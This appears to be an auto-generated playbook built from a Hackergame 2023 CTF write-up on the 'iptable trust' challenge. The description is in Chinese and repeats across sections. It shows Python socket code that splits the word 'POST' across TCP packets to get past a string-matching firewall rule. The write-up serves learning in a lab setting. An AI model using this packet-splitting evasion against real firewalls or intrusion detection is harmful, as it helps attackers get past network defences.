# iptable trust

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8CE5E8395756CA54`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/yezhiyi9670/iptable-trust/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/yezhiyi9670/iptable-trust/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

正常情况下一个 POST 请求是这样的： 这样的请求文本可以通过 nc {target_ip}:18080 < request1.txt 发送给服务器。 而防火墙规则恰恰拦截了包含字符串 POST 的请求。HTTP 标准要求的 POST 格式必须包含完整的，ASCII 编码的 POST，大小写也不能互换，main.go 与 Golang 的 HTTP 库源代码也都表明了这一点。似乎没有办法绕过 POST。 然而，仔细思考，防火墙拦截的不是含 POST 的请求，而是含 POST 的 TCP 数据包！HTTP 是一种可以分块传输的协议，一个 TCP 数据包并不一定要包含完整的请求。于是，可以将单词 POST 拆分到两个数据包中。这一行为无法通过 nc 做到，可以用 Python socket 实现。 立刻获得 flag。

## Concept

正常情况下一个 POST 请求是这样的： 这样的请求文本可以通过 nc {target_ip}:18080 < request1.txt 发送给服务器。 而防火墙规则恰恰拦截了包含字符串 POST 的请求。HTTP 标准要求的 POST 格式必须包含完整的，ASCII 编码的 POST，大小写也不能互换，main.go 与 Golang 的 HTTP 库源代码也都表明了这一点。似乎没有办法绕过 POST。 然而，仔细思考，防火墙拦截的不是含 POST 的请求，而是含 POST 的 TCP 数据包！HTTP 是一种可以分块传输的协议，一个 TCP 数据包并不一定要包含完整的请求。于是，可以将单词 POST 拆分到两个数据包中。这一行为无法通过 nc 做到，可以用 Python socket 实现。 立刻获得 flag。

## Objective

Reproduce the documented solution for iptable trust and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 我的 POST
- 我的 POST (command 2)
- 我的 P
- Flags

## Tools

netcat, python

## Phases

### analysis: 我的 POST

正常情况下一个 POST 请求是这样的： 这样的请求文本可以通过 nc {target_ip}:18080 < request1.txt 发送给服务器。 而防火墙规则恰恰拦截了包含字符串 POST 的请求。HTTP 标准要求的 POST 格式必须包含完整的，ASCII 编码的 POST，大小写也不能互换，main.go 与 Golang 的 HTTP 库源代码也都表明了这一点。似乎没有办法绕过 POST。 然而，仔细思考，防火墙拦截的不是含 POST 的请求，而是含 POST 的 TCP 数据包！HTTP 是一种可以分块传输的协议，一个 TCP 数据包并不一定要包含完整的请求。于是，可以将单词 POST 拆分到两个数据包中。这一行为无法通过 nc 做到，可以用 Python socket 实现。 立刻获得 flag。

Documented artifact:
POST / HTTP/1.1
Host: {target_ip}
Content-Length: 14

239:[redacted]

### analysis: 我的 POST (command 2)

正常情况下一个 POST 请求是这样的： 这样的请求文本可以通过 nc {target_ip}:18080 < request1.txt 发送给服务器。 而防火墙规则恰恰拦截了包含字符串 POST 的请求。HTTP 标准要求的 POST 格式必须包含完整的，ASCII 编码的 POST，大小写也不能互换，main.go 与 Golang 的 HTTP 库源代码也都表明了这一点。似乎没有办法绕过 POST。 然而，仔细思考，防火墙拦截的不是含 POST 的请求，而是含 POST 的 TCP 数据包！HTTP 是一种可以分块传输的协议，一个 TCP 数据包并不一定要包含完整的请求。于是，可以将单词 POST 拆分到两个数据包中。这一行为无法通过 nc 做到，可以用 Python socket 实现。 立刻获得 flag。

```python
import socket
from time import sleep

tcp_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

server_addr = ("{target_ip}", 18080)
tcp_socket.connect(server_addr)

data1 = '''PO'''
data2 = '''ST / HTTP/1.1
Host: example.com
Content-Length: 14

239:[redacted]
'''
# 注意 Content-Length 要与 token 实际长度匹配

tcp_socket.send(data1.encode())
sleep(1)
tcp_socket.send(data2.encode())
tcp_socket.send(''.encode())

msg = tcp_socket.recv(2048)
print(msg.decode())

tcp_socket.close()
```

### analysis: 我的 P

这个防火墙规则似乎不太能看得懂，但是题目叫“我的 P”，为何不试试将 P 拆分到第一个数据包，其余拆分到第二个数据包呢？ Yes! 这应该是个非预期解*

```python
data1 = '''P'''
data2 = '''OST / HTTP/1.1
Host: example.com
Content-Length: 14

239:[redacted]
'''
# 注意 Content-Length 要与 token 实际长度匹配
```

### flag_recovery: Flags

Easy splitter. 指拆分数据包。 Reserved bytes. 我不到啊

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: Flags (command 2)

Easy splitter. 指拆分数据包。 Reserved bytes. 我不到啊

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/yezhiyi9670/iptable-trust/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/yezhiyi9670/iptable-trust/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
